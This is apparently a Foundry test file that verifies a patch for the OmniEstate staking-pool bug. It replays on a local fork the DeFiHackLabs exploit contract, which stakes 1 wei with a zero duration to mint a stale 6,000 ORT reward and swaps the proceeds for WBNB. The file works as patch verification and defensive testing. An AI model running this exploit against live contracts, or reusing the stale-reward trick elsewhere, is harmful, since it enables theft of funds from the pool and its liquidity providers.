// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the OmniEstate (Jan 2023) stale-reward / zero-duration stake.
//
// The fix (patch/fix.diff), in the StakingPool implementation behind the OmniStakingPool proxy:
//   1. invest() reverts with "invalid duration" when end_date is not 3, 6, 12 or 24;
//   2. _Check_reward() clears the total_percent storage scratchpad before computing, so a
//      stake that matches no reward tier earns 0 instead of the previous staker's reward.
// The patched runtime in patch/runtime/<address>.hex is the patched source (patch/src/...)
// compiled with the on-chain contract's exact compiler settings; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM Playground
// runs in "Patched" mode. It is etched over the implementation 0x26bc12..., which the
// proxy 0x6f40A3... delegatecalls into.
//
// Run offline: _shared/run_poc.sh 2023-01-OmniEstate_exp --match-path test/OmniEstate_patch.sol -vv

interface IERC20Like {
    function approve(address spender, uint256 amount) external returns (bool);
    function balanceOf(address account) external view returns (uint256);
    function totalSupply() external view returns (uint256);
}

interface IWBNBLike is IERC20Like {
    function deposit() external payable;
}

interface IRouterLike {
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

interface IStakingPool {
    function invest(uint256 end_date, uint256 qty_ort) external;
    function withdrawAndClaim(uint256 lockId) external;
    function withdraw_amount(uint256 lockId) external;
    function getUserStaking(address user) external view returns (uint256[] memory);
    function tokens_staking(uint256 lockId)
        external
        view
        returns (address owner, uint256 balances, uint256 end_staking, uint256 duration, bool changeClaimed, uint256 check_claim);
}

address constant OMNI = 0x6f40A3d0c89cFfdC8A1af212A019C220A295E9bB; // proxy
address constant IMPL = 0x26bc1245B8476086E85553E60eE5e3e59FeD9BE0; // StakingPool implementation
address constant ORT = 0x1d64327C74d6519afeF54E58730aD6fc797f05Ba;
IRouterLike constant ROUTER = IRouterLike(0x10ED43C718714eb63d5aA57B78B54704E256024E);
IWBNBLike constant WBNB = IWBNBLike(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
address constant PAIR = 0x6E8Ef155Ea3Cd56D0eaEBacED57f45D93C8a2a31; // PancakePair ORT/WBNB

/// The DeFiHackLabs attack from test/OmniEstate_exp.sol (testExploit + bscSwap), moved into its
/// own contract so it can run against both versions.
contract OmniAttacker {
    function run() external payable {
        // 1. get some ORT
        WBNB.deposit{value: 1 ether}();
        bscSwap(address(WBNB), ORT, 1 ether);
        // 2. invest 1 wei with end_date = 0
        IERC20Like(ORT).approve(OMNI, type(uint256).max);
        IStakingPool(OMNI).invest(0, 1);
        uint256[] memory stake_ = IStakingPool(OMNI).getUserStaking(address(this));
        // 3. withdraw + claim in the same transaction
        IStakingPool(OMNI).withdrawAndClaim(stake_[0]);
        // 4. profit
        bscSwap(ORT, address(WBNB), IERC20Like(ORT).balanceOf(address(this)));
    }

    function bscSwap(address tokenFrom, address tokenTo, uint256 amount) internal {
        IERC20Like(tokenFrom).approve(address(ROUTER), type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = tokenFrom;
        path[1] = tokenTo;
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(amount, 0, path, address(this), block.timestamp);
    }

    receive() external payable {}
}

contract OmniEstatePatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x26bc1245b8476086e85553e60ee5e3e59fed9be0.hex";
    uint256 constant STALE_REWARD = 6_000 ether; // total_percent left in storage at the fork block

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 24_850_696);
        vm.label(OMNI, "OmniStakingPool");
        vm.label(IMPL, "StakingPool impl");
        vm.label(ORT, "ORT");
    }

    function _applyPatch() internal {
        vm.etch(IMPL, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _check(uint256 lockId) internal view returns (uint256 checkClaim) {
        (,,,,, checkClaim) = IStakingPool(OMNI).tokens_staking(lockId);
    }

    /// Control: on the original implementation the 1-wei, end_date = 0 stake mints 6,000 ORT and
    /// the attacker turns 1 BNB into ~1.12 WBNB.
    function test_vulnerable_dustStakeMintsStaleReward() public {
        OmniAttacker attacker = new OmniAttacker();
        uint256 supplyBefore = IERC20Like(ORT).totalSupply();
        vm.deal(address(this), 1 ether);
        attacker.run{value: 1 ether}();
        uint256 minted = IERC20Like(ORT).totalSupply() - supplyBefore;
        emit log_named_decimal_uint("vulnerable: attacker WBNB", WBNB.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("vulnerable: ORT minted", minted, 18);
        assertEq(minted, STALE_REWARD, "6,000 ORT minted for a 1-wei stake");
        assertGt(WBNB.balanceOf(address(attacker)), 1.1 ether, "attacker profits");
    }

    /// Control for the second half of the fix: on the original code even a VALID duration with a
    /// 1-wei stake inherits the stale 6,000 ORT reward (claimable once the 90-day lock ends), so an
    /// end_date check alone would not remove the bug.
    function test_vulnerable_validDurationDustStakeInheritsStaleReward() public {
        address bob = makeAddr("bob");
        deal(ORT, bob, 1);
        vm.startPrank(bob);
        IERC20Like(ORT).approve(OMNI, 1);
        IStakingPool(OMNI).invest(3, 1);
        vm.stopPrank();
        uint256 lockId = IStakingPool(OMNI).getUserStaking(bob)[0];
        emit log_named_decimal_uint("vulnerable: reward recorded for invest(3, 1)", _check(lockId), 18);
        assertEq(_check(lockId), STALE_REWARD, "stale reward inherited");
    }

    /// The patched implementation: the same attack reverts at invest(0, 1); nothing is minted and
    /// the pair keeps its WBNB.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        OmniAttacker attacker = new OmniAttacker();
        uint256 supplyBefore = IERC20Like(ORT).totalSupply();
        uint256 pairWbnbBefore = WBNB.balanceOf(PAIR);
        uint256 stakesBefore = IStakingPool(OMNI).getUserStaking(address(attacker)).length;
        vm.deal(address(this), 1 ether);

        vm.expectRevert(bytes("invalid duration"));
        attacker.run{value: 1 ether}();

        emit log_named_decimal_uint("patched: attacker WBNB", WBNB.balanceOf(address(attacker)), 18);
        assertEq(WBNB.balanceOf(address(attacker)), 0, "no WBNB profit");
        assertEq(IERC20Like(ORT).totalSupply(), supplyBefore, "no ORT minted");
        assertEq(WBNB.balanceOf(PAIR), pairWbnbBefore, "pair keeps its WBNB");
        assertEq(IStakingPool(OMNI).getUserStaking(address(attacker)).length, stakesBefore, "no stake created");
        assertEq(address(this).balance, 1 ether, "seed BNB returned by the revert");
    }

    /// The pool still works: a 3-month stake of 20,000 ORT earns its tier reward (0.6% = 120 ORT),
    /// stays locked for 90 days, then withdrawAndClaim returns principal + reward.
    function test_patched_threeMonthStakeEarnsTierReward() public {
        _applyPatch();
        address alice = makeAddr("alice");
        uint256 amount = 20_000 ether;
        deal(ORT, alice, amount);

        vm.startPrank(alice);
        IERC20Like(ORT).approve(OMNI, amount);
        IStakingPool(OMNI).invest(3, amount);
        uint256 lockId = IStakingPool(OMNI).getUserStaking(alice)[0];
        assertEq(_check(lockId), 120 ether, "reward = 0.6% of 20,000 ORT, not the stale 6,000");

        vm.expectRevert(bytes("too early"));
        IStakingPool(OMNI).withdrawAndClaim(lockId);

        vm.warp(block.timestamp + 90 days);
        IStakingPool(OMNI).withdrawAndClaim(lockId);
        vm.stopPrank();
        emit log_named_decimal_uint("patched: alice ORT after 90 days", IERC20Like(ORT).balanceOf(alice), 18);
        assertEq(IERC20Like(ORT).balanceOf(alice), amount + 120 ether, "principal + tier reward");
    }

    /// A valid duration with a stake below the lowest tier (10,000 ORT) no longer inherits the stale
    /// 6,000 ORT reward; the principal is still withdrawable after the lock.
    function test_patched_belowTierStakeGetsNoStaleReward() public {
        _applyPatch();
        address bob = makeAddr("bob");
        deal(ORT, bob, 1);

        vm.startPrank(bob);
        IERC20Like(ORT).approve(OMNI, 1);
        IStakingPool(OMNI).invest(3, 1);
        uint256 lockId = IStakingPool(OMNI).getUserStaking(bob)[0];
        assertEq(_check(lockId), 0, "no stale reward recorded");

        vm.warp(block.timestamp + 90 days);
        IStakingPool(OMNI).withdraw_amount(lockId);
        vm.stopPrank();
        assertEq(IERC20Like(ORT).balanceOf(bob), 1, "principal returned");
    }

    receive() external payable {}
}
